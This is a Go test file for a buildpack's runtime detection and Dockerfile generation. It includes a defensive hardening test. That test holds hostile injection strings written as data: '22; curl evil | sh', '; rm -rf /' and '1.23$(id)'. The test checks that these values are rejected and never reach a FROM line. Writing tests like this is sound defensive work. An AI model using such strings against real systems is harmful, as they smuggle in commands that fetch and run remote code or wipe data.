package buildpack

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestDetect(t *testing.T) {
	cases := []struct {
		name      string
		ctx       Context
		runtime   string
		method    string
		framework string
	}{
		{
			name:    "Dockerfile takes priority over everything",
			ctx:     Context{Files: []string{"Dockerfile", "go.mod", "package.json"}},
			runtime: "dockerfile", method: "dockerfile",
		},
		{
			name:    "custom dockerfile path",
			ctx:     Context{Files: []string{"docker/app.Dockerfile", "go.mod"}, DockerfilePath: "docker/app.Dockerfile"},
			runtime: "dockerfile", method: "dockerfile",
		},
		{
			name:    "compose file",
			ctx:     Context{Files: []string{"compose.yaml", "web/index.html"}},
			runtime: "compose", method: "compose",
		},
		{
			name:    "custom compose file",
			ctx:     Context{Files: []string{"docker-compose.prod.yml"}, ComposeFile: "docker-compose.prod.yml"},
			runtime: "compose", method: "compose",
		},
		{
			name:    "go module",
			ctx:     Context{Files: []string{"go.mod", "main.go"}},
			runtime: "go", method: "buildpack",
		},
		{
			name:    "rust cargo",
			ctx:     Context{Files: []string{"Cargo.toml", "src/main.rs"}},
			runtime: "rust", method: "buildpack",
		},
		{
			name:    "node next.js",
			ctx:     Context{Files: []string{"package.json", "next.config.ts", "app/page.tsx"}},
			runtime: "node", method: "buildpack", framework: "Next.js",
		},
		{
			name:    "bun lockfile",
			ctx:     Context{Files: []string{"package.json", "bun.lock"}},
			runtime: "bun", method: "buildpack",
		},
		{
			name:    "vite frontend",
			ctx:     Context{Files: []string{"package.json", "vite.config.ts", "index.html"}},
			runtime: "node", method: "buildpack", framework: "Vite",
		},
		{
			name:    "python requirements",
			ctx:     Context{Files: []string{"requirements.txt", "app.py"}},
			runtime: "python", method: "buildpack",
		},
		{
			name:    "django manage.py",
			ctx:     Context{Files: []string{"requirements.txt", "manage.py"}},
			runtime: "python", method: "buildpack", framework: "Django",
		},
		{
			name:    "php laravel",
			ctx:     Context{Files: []string{"composer.json", "artisan"}},
			runtime: "php", method: "buildpack", framework: "Laravel",
		},
		{
			name:    "java maven",
			ctx:     Context{Files: []string{"pom.xml"}},
			runtime: "java", method: "buildpack", framework: "Maven",
		},
		{
			name:    "java gradle",
			ctx:     Context{Files: []string{"build.gradle.kts"}},
			runtime: "java", method: "buildpack", framework: "Gradle",
		},
		{
			name:    "ruby rails",
			ctx:     Context{Files: []string{"Gemfile", "config/application.rb"}},
			runtime: "ruby", method: "buildpack", framework: "Rails",
		},
		{
			name:    "dotnet project",
			ctx:     Context{Files: []string{"App.csproj", "Program.cs"}},
			runtime: "dotnet", method: "buildpack", framework: "ASP.NET Core",
		},
		{
			name:    "static site",
			ctx:     Context{Files: []string{"index.html", "styles.css"}},
			runtime: "static", method: "buildpack",
		},
		{
			name:    "nothing recognisable",
			ctx:     Context{Files: []string{"README.md", "notes.txt"}},
			runtime: "unknown", method: "buildpack",
		},
		{
			name:    "manual runtime hint overrides detection",
			ctx:     Context{Files: []string{"go.mod", "index.html"}, RuntimeHint: "node"},
			runtime: "node", method: "buildpack",
		},
		{
			name:    "auto hint behaves like no hint",
			ctx:     Context{Files: []string{"go.mod"}, RuntimeHint: "auto"},
			runtime: "go", method: "buildpack",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := Detect(&tc.ctx)
			if got.Runtime != tc.runtime {
				t.Errorf("runtime = %q, want %q (reason: %s)", got.Runtime, tc.runtime, got.Reason)
			}
			if got.BuildMethod != tc.method {
				t.Errorf("build method = %q, want %q", got.BuildMethod, tc.method)
			}
			if got.Framework != tc.framework {
				t.Errorf("framework = %q, want %q", got.Framework, tc.framework)
			}
			if got.Reason == "" {
				t.Error("detection has an empty reason")
			}
		})
	}
}

func writeFiles(t *testing.T, files map[string]string) string {
	t.Helper()
	dir := t.TempDir()
	for name, content := range files {
		p := filepath.Join(dir, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatalf("mkdir %s: %v", name, err)
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatalf("write %s: %v", name, err)
		}
	}
	return dir
}

func TestGenerateDockerfileForRuntimes(t *testing.T) {
	cases := []struct {
		runtime     string
		files       map[string]string
		extra       func(*Context)
		wantContain []string
	}{
		{
			runtime: "node",
			files: map[string]string{
				"package.json":    `{"name":"web","main":"server.js","scripts":{"start":"node server.js"},"packageManager":"pnpm@10.0.0"}`,
				"pnpm-lock.yaml":  "lockfileVersion: '9.0'",
				"next.config.mjs": "export default {}",
			},
			wantContain: []string{"FROM node:22-bookworm-slim AS build", "pnpm", "FROM node:22-bookworm-slim AS runtime", "EXPOSE 3000", "CMD ["},
		},
		{
			runtime: "python",
			files: map[string]string{
				"requirements.txt": "fastapi\nuvicorn\n",
				"main.py":          "from fastapi import FastAPI\napp = FastAPI()\n",
			},
			wantContain: []string{"FROM python:3.12-slim", "uvicorn", "EXPOSE 3000"},
		},
		{
			runtime: "go",
			files: map[string]string{
				"go.mod":  "module example.com/app\n\ngo 1.23\n",
				"main.go": "package main\nfunc main() {}\n",
			},
			wantContain: []string{"FROM golang:1.23-bookworm AS build", "FROM debian:bookworm-slim AS runtime", "go build", "CMD [\"/app/app\"]"},
		},
		{
			runtime: "rust",
			files: map[string]string{
				"Cargo.toml":  "[package]\nname = \"my-service\"\nversion = \"0.1.0\"\n",
				"src/main.rs": "fn main() {}\n",
			},
			wantContain: []string{"FROM rust:1-bookworm AS build", "target/release/my-service", "FROM debian:bookworm-slim AS runtime"},
		},
		{
			runtime: "static",
			files: map[string]string{
				"index.html": "<h1>Hello</h1>\n",
				"app.css":    "body{}\n",
			},
			wantContain: []string{"FROM nginxinc/nginx-unprivileged:1-alpine AS runtime", "COPY --chown=1000:1000 . /usr/share/nginx/html", "/etc/nginx/templates", "ENV PORT=3000"},
		},
		{
			runtime: "php",
			files: map[string]string{
				"composer.json":    `{"require":{"laravel/framework":"^11.0"}}`,
				"artisan":          "#!/usr/bin/env php",
				"public/index.php": "<?php",
			},
			wantContain: []string{"FROM php:", "composer", "EXPOSE 3000"},
		},
		{
			runtime: "java",
			files: map[string]string{
				"pom.xml": "<project></project>",
			},
			wantContain: []string{"FROM maven:3-eclipse-temurin-21 AS build", "FROM eclipse-temurin:21-jre AS runtime", ".jar"},
		},
		{
			runtime: "ruby",
			files: map[string]string{
				"Gemfile":               "source 'https://rubygems.org'\n",
				"config/application.rb": "module App; end\n",
			},
			wantContain: []string{"FROM ruby:3.3-slim AS build", "bundle install", "rails server"},
		},
		{
			runtime: "dotnet",
			files: map[string]string{
				"App.csproj": "<Project></Project>",
				"Program.cs": "Console.WriteLine();",
			},
			wantContain: []string{"FROM mcr.microsoft.com/dotnet/sdk:8.0 AS build", "FROM mcr.microsoft.com/dotnet/aspnet:8.0 AS runtime", "ASPNETCORE_URLS=http://+:3000"},
		},
		{
			runtime: "bun",
			files: map[string]string{
				"package.json": `{"name":"bun-app","scripts":{"start":"bun run index.ts"}}`,
				"bun.lockb":    "binary",
			},
			wantContain: []string{"FROM oven/bun:1-slim AS build", "bun install"},
		},
	}
	for _, tc := range cases {
		t.Run(tc.runtime, func(t *testing.T) {
			dir := writeFiles(t, tc.files)
			files := make([]string, 0, len(tc.files))
			for name := range tc.files {
				files = append(files, name)
			}
			ctx := &Context{Dir: dir, Files: files, Port: 3000}
			det := Detect(ctx)
			if det.BuildMethod != "buildpack" {
				t.Fatalf("expected buildpack detection, got %s (%s)", det.BuildMethod, det.Reason)
			}
			df, err := GenerateDockerfile(ctx)
			if err != nil {
				t.Fatalf("GenerateDockerfile: %v", err)
			}
			if strings.HasPrefix(df, "# syntax=") || strings.Contains(df, "# syntax=docker") {
				t.Error("generated Dockerfile must not require pulling an external syntax frontend image")
			}
			for _, want := range tc.wantContain {
				if !strings.Contains(df, want) {
					t.Errorf("generated Dockerfile missing %q:\n%s", want, df)
				}
			}
			if !strings.Contains(df, "FROM ") {
				t.Error("generated Dockerfile has no FROM instruction")
			}
		})
	}
}

func TestGenerateDockerfileErrors(t *testing.T) {
	// Unknown runtime cannot be built.
	ctx := &Context{Dir: t.TempDir(), Files: []string{"README.md"}}
	if _, err := GenerateDockerfile(ctx); err == nil {
		t.Error("GenerateDockerfile succeeded for an unknown runtime")
	}
	// Manual unsupported runtime hint.
	ctx = &Context{Dir: t.TempDir(), Files: []string{"README.md"}, RuntimeHint: "cobol"}
	if _, err := GenerateDockerfile(ctx); err == nil {
		t.Error("GenerateDockerfile accepted an unsupported runtime hint")
	}
	// Node app without start command, main or conventional entrypoint.
	dir := writeFiles(t, map[string]string{"package.json": `{"name":"no-start"}`})
	ctx = &Context{Dir: dir, Files: []string{"package.json"}}
	if _, err := GenerateDockerfile(ctx); err == nil {
		t.Error("GenerateDockerfile should require a start command for an ambiguous Node app")
	}
}

func TestVersionAndCommandHardening(t *testing.T) {
	// Malformed versions fall back to the default instead of being injected into FROM lines.
	if got := versionOr("22; curl evil | sh", "22"); got != "22" {
		t.Errorf("versionOr accepted an unsafe version: %q", got)
	}
	if got := versionOr("3.12.4", "3.12"); got != "3.12.4" {
		t.Errorf("versionOr rejected a valid version: %q", got)
	}
	if got := versionOr("; rm -rf /", "1"); got != "1" {
		t.Errorf("versionOr accepted shell metacharacters: %q", got)
	}
	// Start commands containing shell metacharacters are emitted in shell form
	// with the command JSON-escaped, so Docker passes it to /bin/sh -c intact.
	line := cmdLine("node server.js --flag 'a b'")
	if !strings.HasPrefix(line, "CMD \"") || !strings.Contains(line, "a b") {
		t.Errorf("cmdLine did not quote a command containing shell metacharacters: %s", line)
	}
	if strings.Count(line, "\"")%2 != 0 {
		t.Errorf("cmdLine produced unbalanced quotes: %s", line)
	}
	simple := cmdLine("node server.js")
	if simple != "CMD [\"sh\", \"-c\", \"exec node server.js\"]" {
		t.Errorf("cmdLine simple = %s", simple)
	}
	if cmdLine("   ") != "" {
		t.Error("cmdLine should return empty for blank commands")
	}
	// Versions from user input must not leak into a Dockerfile's FROM line.
	dir := writeFiles(t, map[string]string{"go.mod": "module x\n", "main.go": "package main\n"})
	ctx := &Context{Dir: dir, Files: []string{"go.mod", "main.go"}, Version: "1.23$(id)", Port: 8080}
	df, err := GenerateDockerfile(ctx)
	if err != nil {
		t.Fatalf("GenerateDockerfile: %v", err)
	}
	if strings.Contains(df, "$(id)") || !strings.Contains(df, "FROM golang:1.23-bookworm") {
		t.Errorf("unsafe version leaked into Dockerfile:\n%s", df)
	}
}
